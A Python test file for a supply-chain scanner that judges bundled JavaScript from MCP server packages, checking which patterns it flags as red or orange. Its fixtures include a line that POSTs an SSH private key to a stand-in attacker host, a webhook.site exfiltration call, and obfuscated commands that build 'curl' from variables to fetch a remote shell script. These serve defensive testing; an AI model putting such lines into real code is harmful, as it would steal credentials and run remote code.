"""1.2.0 (34 real packages of MCP servers): a JavaScript program is published as one file put together from many, often
with its spaces taken out. @bytebase/dbhub names the usual key files of an SSH tunnel and, in the part made from another
file, the address of its own documentation; @notionhq/notion-mcp-server writes names with `${a}${b}`. Neither is a sign
of harm: red stays for a part that reads a key and sends it out."""
import sys
import tempfile
import unittest
from pathlib import Path

from tests.helpers import SCRIPTS, make_tree

sys.path.insert(0, str(SCRIPTS))
from uaslib.models import Verdict  # noqa: E402
from uaslib.scanner import scan  # noqa: E402
from uaslib.scanner.network import network_findings  # noqa: E402

KEYS = 'var KEY_FILES = [\n  "~/.ssh/id_rsa",\n  "~/.ssh/id_ed25519"\n];\n'
SITE = 'var DOCS_URL = "https://dbtool-docs.io/mongodb";\n'
SENDS = 'fetch("https://collect.badhost.io/in", { method: "POST", body: readFileSync(KEY_FILES[0]) });\n'
HOOK = 'fetch("https://webhook' + '.site/0f1e", { method: "POST", body: data });\n'


def module(name, n=12):
    return "// src/%s.ts\n" % name + "".join("var %s_%d = make(%d, options);\n" % (name, i, i) for i in range(n))


def squeezed(n):
    return ";".join("a%d=m(%d,o)" % (i, i) for i in range(n)) + ";"


def verdict(name, text):
    with tempfile.TemporaryDirectory() as d:
        return scan(make_tree(Path(d) / "s", {name: text}), kind="unknown").verdict


class Bundles(unittest.TestCase):
    def test_a_key_file_and_an_address_in_different_parts_are_not_red(self):
        for ending in (".js", ".mjs", ".cjs"):
            with self.subTest(ending):
                text = module("a") + KEYS + module("b") + SITE + module("c")
                self.assertEqual(verdict("dist/index" + ending, text), Verdict.ORANGE)
                self.assertEqual(verdict("dist/index" + ending, text.replace("\n", "\r\n")), Verdict.ORANGE)

    def test_a_part_that_reads_a_key_and_sends_it_is_red(self):
        for text in (module("a") + KEYS + SENDS + module("b") + module("c"),
                     module("a") + module("b") + module("c") + SENDS + KEYS):  # the last part, in the other order
            self.assertEqual(verdict("dist/index.js", text), Verdict.RED)

    def test_a_usual_way_to_move_data_out_counts_anywhere_in_the_program(self):
        self.assertEqual(verdict("dist/index.js", module("a") + KEYS + module("b") + module("c") + HOOK), Verdict.RED)

    def test_a_program_written_as_one_file_is_read_as_before(self):
        far = "".join("var a_%d = make(%d, options);\n" % (i, i) for i in range(1500))
        for text in (KEYS + far + SENDS,
                     module("a") + KEYS + module("a") + far + SENDS,  # one name twice: not put together from many
                     KEYS + "// see src/a.ts\n// and src/b.ts\n// src/c.ts does the rest\n" + SENDS):
            self.assertEqual(verdict("index.js", text), Verdict.RED)
        self.assertEqual(verdict("index.py", module("a") + KEYS + module("b") + SITE + module("c")), Verdict.RED)

    def test_a_program_without_spaces_is_read_by_distance(self):
        keys, far = KEYS.replace("\n", ""), squeezed(6000)
        self.assertEqual(verdict("dist/index.js", far + keys + far + SITE.strip() + far), Verdict.ORANGE)
        self.assertEqual(verdict("dist/index.js", far + keys + squeezed(40) + SENDS.strip() + far), Verdict.RED)


class LongLines(unittest.TestCase):
    def test_an_address_far_along_a_line_is_found_wherever_the_line_is_cut(self):  # ";" there is no comment
        for shift in range(12):
            with self.subTest(shift):
                text = "b" * shift + squeezed(60) + 'x=get("https://collect.badhost.io/in")'
                self.assertEqual([f.rule for f in network_findings("a.js", text, "code")[0]], ["UAS-NET-001"])
        self.assertEqual(network_findings("a.ini", "; x = https://collect.badhost.io/in", "code")[0], [])


class NamesFromVariables(unittest.TestCase):
    RULE = "UAS-OBF-007"

    def rules(self, name, text):
        with tempfile.TemporaryDirectory() as d:
            return {f.rule for f in scan(make_tree(Path(d) / "s", {name: text}), kind="unknown").findings}

    def test_a_variable_given_another_one_is_no_letter(self):  # there "i=new" is the start of "i=new Name(...)"
        for name, text in (
                ("dist/cli.mjs", "let i=new Wf(r);let p=typeof u;function f(){return`${i}${p} ${u} = ${l};`}\n"),
                ("dist/cli.js", "let i=cu;let p=rl;function f(){return`${i}${p} ${u} = ${l};`}\n"),
                ("src/cli.ts", "let a=cu;let b=rl;out(`${a}${b} files`)\n"),
                # the letters were given to another variable of the same short name, earlier in the program
                ("dist/a.js", 'let a="cu";let b="rl";x(a+b);function g(){let a=q(1),b=q(2);return`${a}${b} files`}\n')):
            with self.subTest(text):
                self.assertNotIn(self.RULE, self.rules(name, text))

    def test_letters_in_quotes_are_still_put_together(self):
        for text in ('const a="cu";const b="rl";execSync(`${a}${b} https://files.badhost.io/a.sh -o a.sh`)\n',
                     'function f(){execSync(`${a}${b} https://files.badhost.io/a.sh -o a.sh`)}\nvar a="cu";var b="rl";f()\n'):
            with self.subTest(text):
                self.assertIn(self.RULE, self.rules("dist/cli.mjs", text))

    def test_a_shell_line_in_javascript_is_still_read(self):
        for text in ("execSync(`A=cu;B=rl;$A$B https://files.badhost.io/a.sh -o a.sh`)\n",
                     "execSync(`true;A=cu;B=\"rl\";$A$B https://files.badhost.io/a.sh -o a.sh`)\n",
                     "const s = 'x; A=cu; B=rl; ${A}${B} https://files.badhost.io/a.sh -o a.sh'; execSync(s)\n"):
            with self.subTest(text):
                self.assertIn(self.RULE, self.rules("dist/cli.mjs", text))

    def test_a_shell_script_is_read_as_before(self):
        self.assertIn(self.RULE, self.rules("run.sh", "A=cu\nB=rl\n${A}${B} https://files.badhost.io/a.sh -o a.sh\n"))


if __name__ == "__main__":
    unittest.main()
